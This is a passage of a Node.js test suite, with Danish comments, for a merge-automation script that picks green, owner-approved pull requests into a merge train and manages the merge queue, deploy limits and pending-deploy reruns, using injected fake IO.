// Tests for scripts/merge-autotrain.mjs (#7654).
// Koer: node --test scripts/merge-autotrain.test.mjs

import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import { existsSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { after, describe, it } from 'node:test';
import { TRUSTED_GATE_EVENT } from './review-gate.mjs';
import { OWNER_GO_MARKER, classifyPr } from './merge-queue-classify.mjs';
import { fileURLToPath } from 'node:url';

import {
  CODEX_REQUEST_COMMENT,
  codexRequestBody,
  CODEX_RETRY_MS,
  QUEUE_CI_TIMEOUT_MINUTES,
  TRAIN_MAX_BATCH,
  TRAIN_MAX_DEPLOY,
  DEPLOY_MAX_ATTEMPTS,
  RAILWAY_ENVIRONMENT,
  healPendingDeploy,
  pendingDeployAction,
  classifyForTrain,
  codexReviewCandidates,
  completeFileList,
  dependabotBlindSpotOnly,
  dependabotClassification,
  isDependabotAuthor,
  versionBumpKind,
  confirmBeforeQueue,
  decideAction,
  decideCodexRerequest,
  deployImpact,
  evaluatePr,
  evaluateOne,
  hasOwnerMergeApproval,
  mainVerifiedFromRuns,
  parseArgs,
  queueArgs,
  requiredChecksStatus,
  requestStaleCodexReviews,
  reviewGateStatus,
  run as runRaw,
  selectTrain,
} from './merge-autotrain.mjs';
import {
  ALERT_AFTER_RUNS,
  REASON,
  guardFindings,
  hookLines,
  latestOwnerMarkerSha,
  needsCiFacts,
  nextGuardState,
  restartCandidates,
  runMergeGuard,
} from './merge-guard.mjs';

// Merge-resultat-vagten (#5271) bygger et rigtigt worktree; her lader den alt passere,
// medmindre en test selv injicerer en vagt.
const passAllGuard = ({ train }) => ({ ok: true, allowed: train.map((p) => p.number), failed: [] });
const run = (opts) => runRaw({ mergeResultGuard: passAllGuard, notifyGuardRejections: () => {}, ...opts });

const HEAD = 'a'.repeat(40);
const OWNER = 'NicolaiDolmer';
const GREEN_REQUIRED = [{ name: 'backend-tests', bucket: 'pass' }, { name: 'gitleaks', bucket: 'pass' }];
const GREEN_ALL = [{ name: 'review-gate', bucket: 'pass', event: 'review-gate-status-verified', startedAt: '2026-11-04T10:00:00Z' }];
const STANDING = { category: 'c', label: '(c) Dependabot/docs/CI-hooks-test', reason: 'docs uden spillertekst', ownerGo: false };
const OWNER_GO = { category: 'ejer-go', label: 'kraever ejer-go', reason: 'UI: frontend/src/x.jsx', ownerGo: true };

function pr(overrides = {}) {
  return { number: 100, title: 'docs: noget', isDraft: false, baseRefName: 'main', mergeable: 'MERGEABLE', headRefOid: HEAD, labels: [], comments: [], isCrossRepository: false, ...overrides };
}

const QUIET = { deploys: false, solo: false };
const DEPLOYS = { deploys: true, solo: false };

function evalWith(overrides = {}, ctx = {}) {
  return evaluatePr(pr(overrides), { requiredChecks: GREEN_REQUIRED, allChecks: GREEN_ALL, classification: STANDING, ownerLogin: OWNER, deploy: QUIET, ...ctx });
}

describe('requiredChecksStatus', () => {
  it('groen naar alle er pass/skipping og mindst een er pass', () => {
    assert.equal(requiredChecksStatus([...GREEN_REQUIRED, { name: 's', bucket: 'skipping' }]).green, true);
  });
  it('tom liste, kun skipping, pending og fail er ikke groen', () => {
    assert.equal(requiredChecksStatus([]).green, false);
    assert.equal(requiredChecksStatus(null).green, false);
    assert.equal(requiredChecksStatus([{ name: 's', bucket: 'skipping' }]).green, false);
    assert.match(requiredChecksStatus([{ name: 'ci', bucket: 'pending' }]).reason, /afventer/);
    assert.match(requiredChecksStatus([{ name: 'ci', bucket: 'fail' }]).reason, /roed/);
  });
});

describe('reviewGateStatus', () => {
  it('kun den efterproevede status taeller (#9055); raa checks og gamle pull_request_target-raekker afvises', () => {
    assert.equal(reviewGateStatus([{ name: 'review-gate', bucket: 'pass', event: 'pull_request' }]).green, false);
    assert.equal(reviewGateStatus([{ name: 'review-gate', bucket: 'pass', event: 'pull_request_target' }]).green, false);
    assert.equal(reviewGateStatus([{ name: 'review-gate', bucket: 'pass', event: '' }]).green, false);
    assert.equal(reviewGateStatus([{ name: 'review-gate', bucket: 'pass', event: TRUSTED_GATE_EVENT }]).green, true);
    assert.match(reviewGateStatus([{ name: 'review-gate', bucket: 'fail', event: TRUSTED_GATE_EVENT, reason: 'review-gate-status ikke betroet (x)' }]).reason, /ikke betroet/);
    assert.match(reviewGateStatus([]).reason, /intet betroet review-gate/);
    assert.equal(reviewGateStatus([]).green, false);
  });
  it('nyeste koersel afgoer', () => {
    const runs = [
      { name: 'review-gate', bucket: 'pass', event: 'review-gate-status-verified', startedAt: '2026-11-04T09:00:00Z' },
      { name: 'review-gate', bucket: 'fail', event: 'review-gate-status-verified', startedAt: '2026-11-04T10:00:00Z' },
    ];
    assert.equal(reviewGateStatus(runs).green, false);
    assert.equal(reviewGateStatus([runs[1], { ...runs[0], startedAt: '2026-11-04T11:00:00Z' }]).green, true);
  });
  it('en koersel uden starttid regnes som nyest (som league-check.ps1)', () => {
    const runs = [
      { name: 'review-gate', bucket: 'pass', event: 'review-gate-status-verified', startedAt: '2026-11-04T10:00:00Z' },
      { name: 'review-gate', bucket: 'pending', event: 'review-gate-status-verified', startedAt: '0001-01-01T00:00:00Z' },
    ];
    assert.match(reviewGateStatus(runs).reason, /afventer/);
  });
});

describe('hasOwnerMergeApproval', () => {
  const marker = (sha) => `ok <!-- merge-autotrain: ejer-merge sha=${sha} -->`;
  it('kraever ejerens konto og nuvaerende hoved', () => {
    assert.equal(hasOwnerMergeApproval([{ author: { login: OWNER }, body: marker(HEAD.slice(0, 7)) }], { headSha: HEAD, ownerLogin: OWNER }), true);
    assert.equal(hasOwnerMergeApproval([{ author: { login: 'someone-else' }, body: marker(HEAD) }], { headSha: HEAD, ownerLogin: OWNER }), false);
    assert.equal(hasOwnerMergeApproval([{ author: { login: OWNER }, body: marker('b'.repeat(40)) }], { headSha: HEAD, ownerLogin: OWNER }), false);
  });
  it('den klaebende klassifikator-markoer er IKKE et go', () => {
    const sticky = '<!-- merge-queue-category: ejer-go -->';
    assert.equal(hasOwnerMergeApproval([{ author: { login: OWNER }, body: sticky }], { headSha: HEAD, ownerLogin: OWNER }), false);
  });
});

describe('evaluatePr (udvaelgelse)', () => {
  it('groen staaende kategori er klar og med i toget', () => {
    const e = evalWith();
    assert.equal(e.ready, true);
    assert.equal(e.eligible, true);
  });
  it('draft, anden base, hold-label og konflikt afvises', () => {
    assert.equal(evalWith({ isDraft: true }).ready, false);
    assert.equal(evalWith({ baseRefName: 'develop' }).ready, false);
    assert.equal(evalWith({ labels: [{ name: 'claude:blocked' }] }).ready, false);
    assert.equal(evalWith({ mergeable: 'CONFLICTING' }).ready, false);
    assert.equal(evalWith({ mergeable: 'UNKNOWN' }).ready, false);
  });
  it('roede/afventende checks eller review-gate afvises', () => {
    assert.equal(evalWith({}, { requiredChecks: [{ name: 'ci', bucket: 'fail' }] }).ready, false);
    assert.equal(evalWith({}, { allChecks: [] }).ready, false);
  });
  it('ejer-go er klar men ikke med i toget uden markoer', () => {
    const e = evalWith({}, { classification: OWNER_GO });
    assert.equal(e.ready, true);
    assert.equal(e.eligible, false);
  });
  it('ejer-go med ejerens markoer paa hovedet er med', () => {
    const comments = [{ author: { login: OWNER }, body: `<!-- merge-autotrain: ejer-merge sha=${HEAD} -->` }];
    assert.equal(evalWith({ comments }, { classification: OWNER_GO }).eligible, true);
  });
  it('manglende klassifikation behandles som ejer-go', () => {
    const e = evalWith({}, { classification: null });
    assert.equal(e.ready, true);
    assert.equal(e.eligible, false);
  });
  it('selectTrain tager prio-PRer foerst (ejer 19/12)', () => {
    const list = [
      { number: 3, eligible: true, deploys: false },
      { number: 9, eligible: true, deploys: false, prio: true },
      { number: 5, eligible: true, deploys: false },
    ];
    assert.deepEqual(selectTrain(list, { maxBatch: 2 }), [9, 3]);
  });

  it('selectTrain tager kun eligible, sorteret', () => {
    const list = [evalWith({ number: 9 }), evalWith({ number: 3 }), evalWith({ number: 5 }, { classification: OWNER_GO })];
    assert.deepEqual(selectTrain(list), [3, 9]);
  });
});

describe('#8331 eet samlet tog + deploy-reglen', () => {
  it('op til TRAIN_MAX_BATCH (8) PR\'er i eet tog, aeldste foerst', () => {
    const list = [1, 2, 3, 4, 5, 6, 7, 8, 9].map((n) => evalWith({ number: n }));
    assert.equal(TRAIN_MAX_BATCH, 8);
    assert.deepEqual(selectTrain(list), [1, 2, 3, 4, 5, 6, 7, 8]);
  });
  it('op til TRAIN_MAX_DEPLOY (5) deploy-PR\'er (de aeldste), sidst i toget (ejer 23/12)', () => {
    const list = [
      evalWith({ number: 10 }, { deploy: DEPLOYS }),
      evalWith({ number: 11 }),
      evalWith({ number: 12 }, { deploy: DEPLOYS }),
      evalWith({ number: 13 }),
      evalWith({ number: 14 }, { deploy: DEPLOYS }),
      ...[15, 16, 17].map((number) => evalWith({ number }, { deploy: DEPLOYS })),
    ];
    assert.equal(TRAIN_MAX_DEPLOY, 5);
    assert.deepEqual(selectTrain(list), [11, 13, 10, 12, 14, 15, 16]);
    assert.deepEqual(selectTrain(list, { maxDeploy: 1 }), [11, 13, 10]);
  });
  it('en solo-PR (migration/motor) er eneste deploy-PR i toget', () => {
    const SOLO = { deploys: true, solo: true };
    const list = [evalWith({ number: 20 }, { deploy: SOLO }), evalWith({ number: 21 }, { deploy: DEPLOYS }), evalWith({ number: 22 })];
    assert.deepEqual(selectTrain(list), [22, 20]);
    const later = [evalWith({ number: 30 }, { deploy: DEPLOYS }), evalWith({ number: 31 }, { deploy: SOLO }), evalWith({ number: 32 }, { deploy: DEPLOYS })];
    assert.deepEqual(selectTrain(later), [30, 32], 'solo venter til et tog for sig selv');
  });
  it('fuldt tog: deploy-PR\'en faar sin plads, de stille venter', () => {
    const list = [evalWith({ number: 1 }, { deploy: DEPLOYS }), ...[2, 3, 4, 5, 6, 7, 8, 9].map((n) => evalWith({ number: n }))];
    assert.deepEqual(selectTrain(list), [2, 3, 4, 5, 6, 7, 8, 1]);
    assert.deepEqual(selectTrain(list, { maxBatch: 1 }), [1]);
  });
  it('ukendt deploy-status taeller som deploy (fail-safe)', () => {
    const unknown = evaluatePr(pr({ number: 7 }), { requiredChecks: GREEN_REQUIRED, allChecks: GREEN_ALL, classification: STANDING, ownerLogin: OWNER });
    assert.equal(unknown.deploys, true);
    assert.deepEqual(selectTrain([unknown, evalWith({ number: 8 }, { deploy: DEPLOYS })]), [7]);
  });
  it('deployImpact bruger koeens fil-regler (merge-queue-files.mjs)', () => {
    assert.deepEqual(deployImpact([{ path: 'docs/GITHUB_WORKFLOW.md' }, { path: 'pr-screens/a.png' }]), { deploys: false, solo: false, needRailway: false, touchesVercel: false });
    assert.equal(deployImpact([{ path: 'backend/lib/economy.js' }]).deploys, true);
    assert.equal(deployImpact(['scripts/x.mjs']).deploys, true, 'Railway bygger igen');
    assert.deepEqual(deployImpact([{ path: 'database/2026-11-17-x.sql' }]), { deploys: true, solo: true, needRailway: true, touchesVercel: false });
    assert.deepEqual(deployImpact([]), { deploys: true, solo: true, needRailway: true, touchesVercel: true });
    assert.deepEqual(deployImpact(null), { deploys: true, solo: true, needRailway: true, touchesVercel: true });
  });
  it('queueArgs: eet tog, hoved pr. PR, CI-frist 90 min og op til TRAIN_MAX_DEPLOY deploy-PRer pr. tog', () => {
    const args = queueArgs({ script: 'q.ps1', train: [11, 13, 10], repo: 'o/r', expectHeads: ['a'.repeat(40), 'b'.repeat(40), 'c'.repeat(40)] });
    const val = (name) => args[args.indexOf(name) + 1];
    assert.equal(val('-Pr'), '11,13,10');
    assert.equal(val('-ExpectHead'), `${'a'.repeat(40)},${'b'.repeat(40)},${'c'.repeat(40)}`);
    assert.equal(QUEUE_CI_TIMEOUT_MINUTES, 90);
    assert.equal(val('-CiTimeoutMinutes'), '90');
    assert.equal(val('-MaxBatch'), String(TRAIN_MAX_BATCH));
    assert.equal(val('-MaxDeployBatch'), String(TRAIN_MAX_DEPLOY));
    assert.equal(val('-Repo'), 'o/r');
  });
  it('merge-queue.ps1: samme MaxBatch-loft, og -ExpectHead er een SHA pr. PR', () => {
    const ps = readFileSync(new URL('./merge-queue.ps1', import.meta.url), 'utf8');
    assert.equal(Number(/\[int\] \$MaxBatch = (\d+)/.exec(ps)?.[1]), TRAIN_MAX_BATCH);
    assert.ok(ps.includes('$ExpectHeads["$($PrNumbers[$i])"] = $expectList[$i]'), 'hoved pr. PR i -Pr-raekkefoelgen');
    assert.ok(ps.includes('$expectList.Count -ne $PrNumbers.Count'), 'antallet skal passe');
  });
});

describe('completeFileList', () => {
  it('kraever at REST-listen er komplet (ellers null = ejer-go)', () => {
    const pages = [[{ filename: 'docs/a.md', additions: 1, deletions: 0 }]];
    assert.deepEqual(completeFileList(pages, 1), [{ path: 'docs/a.md', additions: 1, deletions: 0 }]);
    assert.equal(completeFileList(pages, 2), null);
    assert.equal(completeFileList([], 0), null);
    assert.equal(completeFileList(null, 1), null);
  });
  it('omdoebning vurderes ogsaa paa kildestien', () => {
    const files = completeFileList([[{ filename: 'docs/moved.js', previous_filename: 'backend/lib/economy.js', additions: 0, deletions: 0, status: 'renamed' }]], 1);
    assert.deepEqual(files.map((f) => f.path), ['docs/moved.js', 'backend/lib/economy.js']);
    assert.ok(files[1].deletions > 0, 'kildestien taeller som slettet');
  });
});

describe('confirmBeforeQueue', () => {
  const selected = evalWith({ number: 5 });
  it('ok naar PR\'en stadig er eligible paa samme hoved', () => {
    assert.equal(confirmBeforeQueue(selected, selected).ok, true);
  });
  it('afvist ved nyt hoved eller tabt klarhed', () => {
    assert.match(confirmBeforeQueue(selected, { ...selected, headSha: 'e'.repeat(40) }).reason, /flyttet/);
    assert.equal(confirmBeforeQueue(selected, { ...selected, eligible: false, reason: 'checks: roed' }).ok, false);
    assert.equal(confirmBeforeQueue(selected, null).ok, false);
  });
});

describe('decideAction (koe koerer allerede)', () => {
  it('levende markoer = goer intet, selv med klare PRer', () => {
    const d = decideAction({ activeMarker: { pid: 1, startedAt: '2026-11-04T10:00:00Z' }, train: [1, 2] });
    assert.equal(d.run, false);
    assert.match(d.reason, /koerer allerede/);
  });
  it('ingen markoer + tom liste = ingen koe; ellers koe', () => {
    assert.equal(decideAction({ activeMarker: null, train: [] }).run, false);
    assert.equal(decideAction({ activeMarker: null, train: [4] }).run, true);
  });
});

describe('run (IO injiceret)', () => {
  const dir = mkdtempSync(join(tmpdir(), 'merge-autotrain-'));
  after(() => rmSync(dir, { recursive: true, force: true }));
  const quiet = () => {};

  const NOW = new Date('2026-11-04T12:00:00Z');
  const sameAgain = (selected) => (n) => selected.find((e) => e.number === n);

  it('levende tog-markoer: ingen vurdering, ingen koe', async () => {
    let evaluated = false;
    let queued = false;
    const res = await run({
      argv: [], now: NOW, repoRoot: dir, out: quiet,
      readMarker: () => ({ pid: 42, startedAt: '2026-11-04T11:50:00Z', prs: [1], merged: [] }),
      evaluate: () => { evaluated = true; return []; },
      runQueue: () => { queued = true; return 0; },
    });
    assert.equal(res.action, 'skip-active');
    assert.equal(evaluated, false);
    assert.equal(queued, false);
  });

  it('dry-run: ingen koe, ingen Discord, ingen tilstand', async () => {
    let queued = false;
    let posted = false;
    const stateFile = join(dir, 's2.json');
    const res = await run({
      argv: ['--dry-run'], env: { DISCORD_OPS_WEBHOOK_URL: 'https://example.invalid/hook' }, now: NOW, repoRoot: dir, stateFile, out: quiet,
      readMarker: () => null,
      evaluate: () => [evalWith({ number: 11 })],
      runQueue: () => { queued = true; return 0; },
      fetchFn: async () => { posted = true; return { ok: true }; },
    });
    assert.equal(res.action, 'dry-run');
    assert.deepEqual(res.train, [11]);
    assert.equal(queued, false);
    assert.equal(posted, false);
    assert.throws(() => readFileSync(stateFile, 'utf8'));
  });

  it('#8331: koerer koeen EEN gang med eet samlet tog og lader ejer-go vente', async () => {
    const selected = [evalWith({ number: 21 }), evalWith({ number: 23 }), evalWith({ number: 22 }, { classification: OWNER_GO })];
    const calls = [];
    const result = await run({
      argv: ['--repo', 'o/r'], now: NOW, repoRoot: dir, out: quiet,
      readMarker: () => null, evaluate: () => selected, reevaluate: sameAgain(selected),
      runQueue: ({ train, repo }) => { calls.push({ train, repo }); return 0; },
    });
    assert.deepEqual(calls, [{ train: [21, 23], repo: 'o/r' }]);
    assert.deepEqual(result.queued, [21, 23]);
  });

  it('#8331: deploy-PR\'en koerer sidst i det samlede tog', async () => {
    const selected = [evalWith({ number: 24 }, { deploy: DEPLOYS }), evalWith({ number: 25 }), evalWith({ number: 26 }, { deploy: DEPLOYS })];
    const calls = [];
    await run({
      argv: [], now: NOW, repoRoot: dir, blockFile: join(dir, 'b-deploy.json'), out: quiet,
      readMarker: () => null, evaluate: () => selected, reevaluate: sameAgain(selected),
      runQueue: ({ train }) => { calls.push(train); return 0; },
    });
    assert.deepEqual(calls, [[25, 24, 26]]);
  });

  it('#5271: vagten faar togets hoveder og tager en PR med roedt merge-resultat ud af toget', async () => {
    const selected = [evalWith({ number: 51 }), evalWith({ number: 52 }), evalWith({ number: 53 })];
    const calls = [];
    let guardInput = null;
    const res = await run({
      argv: [], now: NOW, repoRoot: dir, out: quiet,
      readMarker: () => null, evaluate: () => selected, reevaluate: sameAgain(selected),
      mergeResultGuard: ({ train }) => { guardInput = train; return { ok: true, allowed: [51, 53], failed: [{ number: 52, reason: 'eslint-warning-budget fejlede (exit 1)' }] }; },
      runQueue: ({ train, expectHeads }) => { calls.push({ train, expectHeads }); return 0; },
    });
    assert.deepEqual(guardInput.map((p) => p.number), [51, 52, 53]);
    assert.ok(guardInput.every((p) => p.headSha === HEAD));
    assert.deepEqual(calls, [{ train: [51, 53], expectHeads: [HEAD, HEAD] }]);
    assert.deepEqual(res.queued, [51, 53]);
  });

  it('#5271: kan vagten ikke doemme, merges intet i denne koersel', async () => {
    const selected = [evalWith({ number: 54 })];
    let queued = false;
    const res = await run({
      argv: [], now: NOW, repoRoot: dir, out: quiet,
      readMarker: () => null, evaluate: () => selected, reevaluate: sameAgain(selected),
      mergeResultGuard: () => ({ ok: false, allowed: [], failed: [] }),
      runQueue: () => { queued = true; return 0; },
    });
    assert.equal(res.action, 'guard-blocked');
    assert.equal(queued, false);
  });

  it('#5271: vagten lader ingen passere: ingen koe', async () => {
    const selected = [evalWith({ number: 55 })];
    let queued = false;
    const res = await run({
      argv: [], now: NOW, repoRoot: dir, out: quiet,
      readMarker: () => null, evaluate: () => selected, reevaluate: sameAgain(selected),
      mergeResultGuard: () => ({ ok: true, allowed: [], failed: [{ number: 55, reason: 'konflikt' }] }),
      runQueue: () => { queued = true; return 0; },
    });
    assert.equal(res.action, 'none');
    assert.equal(queued, false);
  });

  it('#5271 (Opus P1-2): afviste PR\'er giver plads; toget vaelges igen og skrives paa PR\'en', async () => {
    const selected = [61, 62, 63, 64, 65, 66, 67, 68, 69, 70].map((number) => evalWith({ number }));
    const guardCalls = [];
    let notified = null;
    const calls = [];
    const res = await run({
      argv: [], now: NOW, repoRoot: dir, out: quiet,
      readMarker: () => null, evaluate: () => selected, reevaluate: sameAgain(selected),
      mergeResultGuard: ({ train }) => {
        guardCalls.push(train.map((p) => p.number));
        const bad = train.filter((p) => p.number <= 62).map((p) => ({ number: p.number, reason: 'lint fejlede (exit 1)' }));
        return { ok: true, allowed: train.map((p) => p.number).filter((n) => n > 62), failed: bad };
      },
      notifyGuardRejections: ({ rejected }) => { notified = rejected.map((r) => [r.number, r.headSha]); },
      runQueue: ({ train }) => { calls.push(train); return 0; },
    });
    assert.deepEqual(guardCalls, [[61, 62, 63, 64, 65, 66, 67, 68], [63, 64, 65, 66, 67, 68, 69, 70]]);
    assert.deepEqual(calls, [[63, 64, 65, 66, 67, 68, 69, 70]]);
    assert.deepEqual(res.queued, [63, 64, 65, 66, 67, 68, 69, 70]);
    assert.deepEqual(notified, [[61, HEAD], [62, HEAD]]);
  });

  it('#5271: dry-run kalder aldrig vagten', async () => {
    let called = false;
    await run({
      argv: ['--dry-run'], now: NOW, repoRoot: dir, out: quiet,
      readMarker: () => null, evaluate: () => [evalWith({ number: 56 })],
      mergeResultGuard: () => { called = true; return passAllGuard({ train: [] }); },
      runQueue: () => 0,
    });
    assert.equal(called, false);
  });

  it('nyt hoved efter udvaelgelsen: PR\'en springes over (arver ikke kategori eller ejer-go)', async () => {
    const selected = [evalWith({ number: 31 }), evalWith({ number: 32 })];
    const calls = [];
    const res = await run({
      argv: [], now: NOW, repoRoot: dir, out: quiet,
      readMarker: () => null, evaluate: () => selected,
      reevaluate: (n) => (n === 31 ? { ...selected[0], headSha: 'd'.repeat(40) } : selected[1]),
      runQueue: ({ train }) => { calls.push(train); return 0; },
    });
    assert.deepEqual(calls, [[32]]);
    assert.deepEqual(res.queued, [32]);
  });

  it('en anden koe der starter under den friske vurdering: intet tog', async () => {
    const selected = [evalWith({ number: 41 }), evalWith({ number: 42 })];
    let markerReads = 0;
    const calls = [];
    const res = await run({
      argv: [], now: NOW, repoRoot: dir, out: quiet,
      // 1. laesning: ingen koe. 2. (lige foer koeen startes): en anden koe koerer.
      readMarker: () => (++markerReads >= 2 ? { pid: 7, startedAt: '2026-11-04T11:59:00Z', prs: [], merged: [] } : null),
      evaluate: () => selected, reevaluate: sameAgain(selected),
      runQueue: ({ train }) => { calls.push(train); return 0; },
    });
    assert.deepEqual(calls, []);
    assert.equal(res.action, 'skip-active');
  });

  it('exit 3 (en anden koe naaede at tage markoeren): ingen laas', async () => {
    const blockFile = join(dir, 'b-busy.json');
    const selected = [evalWith({ number: 43 })];
    const res = await run({
      argv: [], now: NOW, repoRoot: dir, blockFile, out: quiet,
      readMarker: () => null, evaluate: () => selected, reevaluate: sameAgain(selected),
      runQueue: () => 3,
    });
    assert.deepEqual(res.results, [{ prs: [43], exit: 3 }]);
    assert.equal(existsSync(blockFile), false);
  });

  it('exit 2 (nogle sprunget over, resten verificeret af koeen): ingen laas', async () => {
    const blockFile = join(dir, 'b-partial.json');
    const selected = [evalWith({ number: 44 }), evalWith({ number: 45 })];
    await run({
      argv: [], now: NOW, repoRoot: dir, blockFile, out: quiet,
      readMarker: () => null, evaluate: () => selected, reevaluate: sameAgain(selected),
      runQueue: () => 2,
    });
    assert.equal(existsSync(blockFile), false);
  });

  it('Codex P1 #7657: koeen faar det vurderede hoved pr. PR med (-ExpectHead)', async () => {
    const selected = [evalWith({ number: 51 }), evalWith({ number: 52, headRefOid: 'c'.repeat(40) })];
    const calls = [];
    await run({
      argv: [], now: NOW, repoRoot: dir, blockFile: join(dir, 'b7.json'), out: quiet,
      readMarker: () => null, evaluate: () => selected, reevaluate: sameAgain(selected),
      runQueue: ({ train, expectHeads }) => { calls.push({ train, expectHeads }); return 0; },
    });
    assert.deepEqual(calls, [{ train: [51, 52], expectHeads: [HEAD, 'c'.repeat(40)] }]);
    const ps = readFileSync(new URL('./merge-queue.ps1', import.meta.url), 'utf8');
    assert.ok(ps.includes('[string] $ExpectHead') && ps.includes('$fresh.headSha -ne $expectedHead'), 'merge-queue.ps1 merger aldrig et andet hoved end det godkendte');
    assert.ok(ps.includes('$recheck.headSha -ne $expectedHead'), 'og igen lige foer merge (efter ventetid/baseline-loesning)');
  });

  it('Codex P1 #7657: exit != 0 stopper toget og laaser, til main er verificeret', async () => {
    const blockFile = join(dir, 'b8.json');
    const selected = [evalWith({ number: 61 }), evalWith({ number: 62 })];
    const calls = [];
    const base = {
      argv: [], now: NOW, repoRoot: dir, blockFile, out: quiet,
      readMarker: () => null, evaluate: () => selected, reevaluate: sameAgain(selected),
    };
    const first = await run({ ...base, runQueue: ({ train }) => { calls.push(train); return 75; } });
    assert.deepEqual(calls, [[61, 62]], 'eet tog, ingen ny koe efter en fejlet/uverificeret koe');
    assert.deepEqual(first.results, [{ prs: [61, 62], exit: 75 }]);
    assert.equal(JSON.parse(readFileSync(blockFile, 'utf8')).pr, 61);
    const blocked = await run({ ...base, checkMain: () => ({ ok: false, reason: 'CI koerer' }), runQueue: () => { throw new Error('maa ikke kaldes'); } });
    assert.equal(blocked.action, 'blocked');
    assert.ok(existsSync(blockFile), 'laasen holder paa tvaers af koersler');
    const lifted = await run({ ...base, checkMain: () => ({ ok: true, reason: 'groen' }), runQueue: ({ train }) => { calls.push(train); return 0; } });
    assert.equal(lifted.action, 'queue');
    assert.ok(!existsSync(blockFile), 'laasen haeves foerst ved positiv verifikation');
  });

  it('#8665: et laast tog spoerger igen ved et ventende deploy, og laasen staar imens', async () => {
    const blockFile = join(dir, 'b-heal.json');
    writeFileSync(blockFile, JSON.stringify({ pr: 61, exit: 75, at: NOW.toISOString() }));
    const seen = [];
    const verified = { ok: false, reason: 'deploy aaaaaaa: pending', deployState: 'pending' };
    const base = {
      argv: [], now: NOW, repoRoot: dir, blockFile, out: quiet, readMarker: () => null, evaluate: () => [],
      checkMain: () => verified, runQueue: () => { throw new Error('maa ikke kaldes'); },
    };
    assert.equal((await run({ ...base, healDeploy: (a) => { seen.push(a.verified); return 'rerun'; } })).action, 'blocked');
    assert.equal((await run({ ...base, healDeploy: () => { throw new Error('gh nede'); } })).action, 'blocked', 'fail-soft');
    assert.deepEqual(seen, [verified]);
    assert.ok(existsSync(blockFile));
  });

  it('#8665 pendingDeployAction: overset udlaegning meldes, ellers spoerges der igen op til loftet', () => {
    const created = new Date(NOW.getTime() - 40 * 60_000).toISOString();
    const deployRun = { id: 7, status: 'completed', run_attempt: 1, created_at: created };
    const verified = { ok: false, deployState: 'pending', headSha: 'a'.repeat(40), run: deployRun };
    const railway = [{ environment: RAILWAY_ENVIRONMENT }];
    const act = (over = {}) => pendingDeployAction({ verified, deployments: railway, needsRailway: true, now: NOW, ...over });
    assert.equal(act(), 'rerun');
    assert.equal(act({ deployments: [{ environment: 'Production – cycling-zone' }] }), 'missed', 'natten til 23/12');
    assert.equal(act({ deployments: [], needsRailway: false }), 'rerun', 'kun hjemmesiden: Railway skal ikke melde noget');
    assert.equal(act({ deployments: [], needsRailway: null }), 'rerun', 'ukendt er ikke bevis for en overset udlaegning');
    assert.equal(act({ deployments: null }), 'rerun', 'ulaeseligt svar er ikke bevis');
    const young = { ...verified, run: { ...deployRun, created_at: new Date(NOW.getTime() - 5 * 60_000).toISOString() } };
    assert.equal(act({ verified: young, deployments: [] }), 'rerun', 'for tidligt at kalde den overset');
    const attempt = (n) => act({ verified: { ...verified, run: { ...deployRun, run_attempt: n } } });
    assert.equal(DEPLOY_MAX_ATTEMPTS, 12);
    assert.equal(attempt(11), 'rerun');
    assert.equal(attempt(12), 'none', 'loftet');
    assert.equal(act({ verified: { ...verified, run: { ...deployRun, status: 'in_progress' } } }), 'none', 'koerer stadig');
    for (const deployState of ['failed', 'unknown', 'waiting', undefined]) assert.equal(act({ verified: { ...verified, deployState } }), 'none');
  });

  it('#8665 healPendingDeploy: skriver kun via run rerun, og aldrig ved dry-run, loft eller overset udlaegning', () => {
    const headSha = 'a'.repeat(40);
    const heal = ({ environments = [RAILWAY_ENVIRONMENT], files = ['backend/server.js'], attempt = 1, dryRun = false, fail = false } = {}) => {
      const calls = [];
      const lines = [];
      const gh = (args) => {
        calls.push(args);
        if (fail) return { status: 1, stdout: '' };
        if (args[1].includes('/deployments?')) return { status: 0, stdout: JSON.stringify(environments.map((environment) => ({ environment }))) };
        if (args[1].includes('/commits/')) return { status: 0, stdout: JSON.stringify({ files: files.map((filename) => ({ filename })) }) };
        return { status: 0, stdout: '' };
      };
      const run = { id: 7, status: 'completed', run_attempt: attempt, created_at: new Date(NOW.getTime() - 40 * 60_000).toISOString() };
      const action = healPendingDeploy({ repo: 'o/r', verified: { ok: false, deployState: 'pending', headSha, run }, now: NOW, dryRun, log: (l) => lines.push(l), gh });
      assert.deepEqual(calls.slice(0, 2), [['api', `repos/o/r/deployments?sha=${headSha}&per_page=100`], ['api', `repos/o/r/commits/${headSha}`]]);
      return { action, writes: calls.slice(2), text: lines.join('\n') };
    };
    const RERUN = [['run', 'rerun', '7', '--repo', 'o/r']];
    const ok = heal();
    assert.deepEqual([ok.action, ok.writes], ['rerun', RERUN]);
    assert.match(ok.text, /attempt 2 af hoejst 12/);
    const missed = heal({ environments: [] });
    assert.deepEqual([missed.action, missed.writes], ['missed', []]);
    assert.match(missed.text, /OVERSET UDLAEGNING.*kraever ejerens ja/);
    assert.deepEqual(heal({ environments: [], files: ['frontend/src/App.jsx'] }).writes, RERUN);
    assert.deepEqual(heal({ dryRun: true }).writes, []);
    const capped = heal({ attempt: 12 });
    assert.deepEqual([capped.action, capped.writes], ['none', []]);
    assert.match(capped.text, /spoerger ikke mere/);
    const failed = heal({ fail: true });
    assert.deepEqual([failed.action, failed.writes], ['rerun', RERUN]);
    assert.match(failed.text, /kunne ikke genkoeres/);
    const untouched = healPendingDeploy({ repo: 'o/r', verified: { ok: false, deployState: 'failed' }, gh: () => { throw new Error('maa ikke kaldes'); } });
    assert.equal(untouched, 'none');
  });

  it('mainVerifiedFromRuns: CI skal vaere groen, og en deploy skal vaere released med groenne release checks', () => {
    const sha = 'a'.repeat(40);
    const green = [{ headSha: sha, status: 'completed', conclusion: 'success' }];
    assert.equal(mainVerifiedFromRuns({ headSha: sha, ciRuns: [] }).ok, false);
    assert.equal(mainVerifiedFromRuns({ headSha: sha, ciRuns: [{ headSha: sha, status: 'in_progress', conclusion: '' }] }).ok, false);
    assert.equal(mainVerifiedFromRuns({ headSha: sha, ciRuns: [{ headSha: sha, status: 'completed', conclusion: 'failure' }] }).ok, false);
    assert.equal(mainVerifiedFromRuns({ headSha: sha, ciRuns: green }).ok, true, 'ingen deploy-koersel = kun CI');
    assert.equal(mainVerifiedFromRuns({ headSha: 'x', ciRuns: [] }).ok, false);
    const run = { id: 9, run_attempt: 1, status: 'completed', head_sha: sha };
